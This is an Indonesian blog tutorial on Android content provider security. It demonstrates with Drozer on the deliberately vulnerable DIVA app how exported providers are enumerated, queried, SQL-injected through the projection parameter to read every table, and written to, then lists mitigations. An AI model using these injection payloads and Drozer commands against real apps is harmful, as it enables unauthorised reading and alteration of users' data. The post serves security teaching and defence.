---
title: Hacking Risks in Android Content Providers
date: '2024-05-20T21:58:20+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /hacking-risks-in-android-content-providers/
author: Danang Avan Maulana
categories:
- Android
- Infosec
- Mobile Pentest
tags:
- Android Pentest
- Infosec
- Mobile Pentest
- SQL Injection
description: 'Risiko keamanan content provider di Android, mulai dari content URI, eksploitasi provider yang diekspor dan SQL injection dengan Drozer di aplikasi DIVA, hingga mitigasinya.'
wp_id: 4665
cover:
  image: Black-Modern-Cryptocurrency-Presentation.png
  alt: Hacking Risks in Android Content Providers
  relative: true
authors:
- dalpan
---

*Content provider* di Android adalah komponen yang mengelola akses ke sekumpulan data terstruktur. Content provider membungkus data aplikasi dan menyediakan antarmuka standar agar data itu bisa dibagikan ke aplikasi lain. Dari sisi keamanan, content provider menentukan siapa saja yang boleh membaca atau mengubah data tersebut, sehingga salah konfigurasi bisa langsung membocorkan data.

**Content URI (Uniform Resource Identifier)**

Konsep dasar content provider adalah *content URI*, yaitu alamat untuk mengakses data di sebuah provider.

**Structure of a Content URI: content://authority/optionalPath/optionalID**

Bagian-bagian content URI:

- `content://`: bagian wajib yang menandakan URI ini adalah content URI.
- `authority`: nama unik content provider, misalnya `com.android.contacts`.
- `optionalPath`: jenis data atau tabel yang diakses, misalnya `notes`.
- `optionalID`: angka untuk mengakses satu baris data tertentu. Jika ada ID, URI menunjuk satu baris; jika tidak, URI menunjuk seluruh kumpulan data.

Content provider mendukung empat operasi dasar (CRUD): *create* (`insert()`), *read* (`query()`), *update* (`update()`), dan *delete* (`delete()`).

Contoh deklarasi content provider di manifest:

```
<provider
android:name=".MyContentProvider"
android:authorities="com.example.provider"
android:permission="com.example.provider.PERMISSION"
android:exported="false"/>
```

Contoh kode untuk mengakses data lewat content provider:

```
Uri uri = Uri.parse("content://com.example.provider/data");
Cursor cursor = getContentResolver().query(uri, null, null, null, null);
if (cursor != null) {
while (cursor.moveToNext()) {
// Proses data dari cursor
}
cursor.close();
}
```

### Exploiting the Exported Content Providers

Untuk praktik, saya memakai aplikasi [DIVA](https://github.com/payatu/diva-android) dan [Drozer](https://github.com/WithSecureLabs/drozer/). Langkah-langkahnya:

**Step 1: Getting Information about the Application**

Pertama, lihat *attack surface* aplikasi DIVA, termasuk content provider yang diekspor, dengan modul `app.package.attacksurface`.

```
run app.package.attacksurface jakhar.aseem.diva
```

![](Screenshot_52.png)

**Step 2: Exploit Exported Content Providers**

Ada satu content provider yang diekspor. Detailnya bisa dilihat dengan modul `app.provider.info`, termasuk apakah ada permission baca/tulis yang melindunginya:

```
run app.provider.info -a jakhar.aseem.diva
```

![](Screenshot_53.png)

**Step 3: Obtaining Data from Content Sources**

Cari content URI yang bisa di-query dengan modul `scanner.provider.finduris`.

```
run scanner.provider.finduris -a jakhar.aseem.diva
```

![](Screenshot_54.png)

**Step 4: Query URI**

Query salah satu URI dengan modul `app.provider.query`. Di sini seluruh isi catatan bisa dibaca oleh aplikasi mana pun:

```
run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes/
```

**Step 5: Looking for SQL Injection in Content Providers**

Untuk mencari SQL injection di content provider, gunakan modul `scanner.provider.injection`. Modul ini memeriksa dua titik injeksi, yaitu parameter *projection* (kolom yang dipilih) dan *selection* (kondisi `WHERE`).

```
run scanner.provider.injection -a jakhar.aseem.diva
```

![](Screenshot_56.png)  
**Step 6: Checking Exposed SQL Tables**

Uji secara manual dengan menyisipkan tanda kutip di projection:

```
run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes/ --projection "'"
```

![](Screenshot_57.png)

Jika muncul error SQLite, berarti input projection masuk langsung ke query, alias rentan SQL injection. Untuk melihat semua tabel di database:

```
run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes/ --projection "* FROM SQLITE_MASTER WHERE type='table';--"
```

**Alternative : Checking All SQL Tables**

Cara lain, gunakan modul `scanner.provider.sqltables` untuk mendaftar semua tabel yang bisa diakses lewat injeksi.

```
run scanner.provider.sqltables -a jakhar.aseem.diva
```

![](Screenshot_59.png)

**Step 7: Extracting Data from Tables**  
Dengan `app.provider.query` dan payload SQL, kita bisa mengambil isi tabel mana pun. Contoh ini mengambil isi tabel `notes`.

```
run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes/ --projection "* FROM notes--"
```

![](Screenshot_60.png)

**Catatan:** jika content provider diekspor tanpa `readPermission` dan `writePermission`, aplikasi mana pun bisa melakukan seluruh operasi CRUD yang diimplementasikan provider tersebut. Pada aplikasi yang menargetkan Android 4.1 (API 16) ke bawah, content provider bahkan diekspor secara default.

### **Inserting Data into the Database Using Content Provider**

Karena provider ini juga mengizinkan operasi tulis, kita bisa menyisipkan catatan baru:

```
run app.provider.insert content://jakhar.aseem.diva.provider.notesprovider/notes/ --string _id 7 --string title Test --string note Hacked-by-Tegalsec
```

### Mitigasi

Langkah mitigasi untuk melindungi content provider:

**Specify `android:exported=false` in Manifest:**  
Jika content provider hanya dipakai internal, set `android:exported="false"` di `AndroidManifest.xml` agar aplikasi lain tidak bisa mengaksesnya. Untuk berbagi data sementara ke aplikasi lain, gunakan `android:grantUriPermissions` dan flag `FLAG_GRANT_READ_URI_PERMISSION`.

```
<provider
android:name=".provider.NotesProvider"
android:authorities="jakhar.aseem.diva.provider.notesprovider"
android:exported="false"/>
```

**Determine CRUD Permission :**  
Jika content provider memang harus diekspor, tetapkan permission untuk operasi baca dan tulis:

```
<provider
android:name=".provider.NotesProvider"
android:authorities="jakhar.aseem.diva.provider.notesprovider"
android:exported="true"
android:readPermission="com.example.READ_PERMISSION"
android:writePermission="com.example.WRITE_PERMISSION"/>
```

**Use `android:protectionLevel` with “Signature” Protection :**  
Jika data hanya dibagikan ke aplikasi buatan developer yang sama, definisikan permission dengan `android:protectionLevel="signature"`, sehingga hanya aplikasi yang ditandatangani dengan sertifikat yang sama yang mendapat izin.

```
<permission
android:name="com.example.READ_PERMISSION"
android:protectionLevel="signature"/>
<permission
android:name="com.example.WRITE_PERMISSION"
android:protectionLevel="signature"/>
```

**Gunakan Metode Query yang Diparameterisasi:**  
Di sisi provider, jangan menyusun query dengan menggabungkan string dari projection atau selection. Gunakan *selection arguments* (`?`) untuk nilai, dan `SQLiteQueryBuilder` dengan `setStrict(true)` serta `setProjectionMap()` agar hanya kolom yang diizinkan yang bisa dipilih. Dari sisi pemanggil, contohnya seperti ini:

```
Cursor cursor = getContentResolver().query(
uri,
projection,
"column_name = ?",
new String[] { "value" },
null
);
```

Referensi:

[Android Hacking – Exploiting Content Providers (payatu.com)](https://payatu.com/blog/exploiting-content-providers/)

[payatu/diva-android: DIVA Android – Damn Insecure and vulnerable App for Android (github.com)](https://github.com/payatu/diva-android)

[Content Provider Exploitation in Diva: A Practical Approach | by Rahul Chandan | Medium](https://medium.com/@r00t7h3ll/content-provider-exploitation-in-diva-a-practical-approach-e9cab9517a4d)
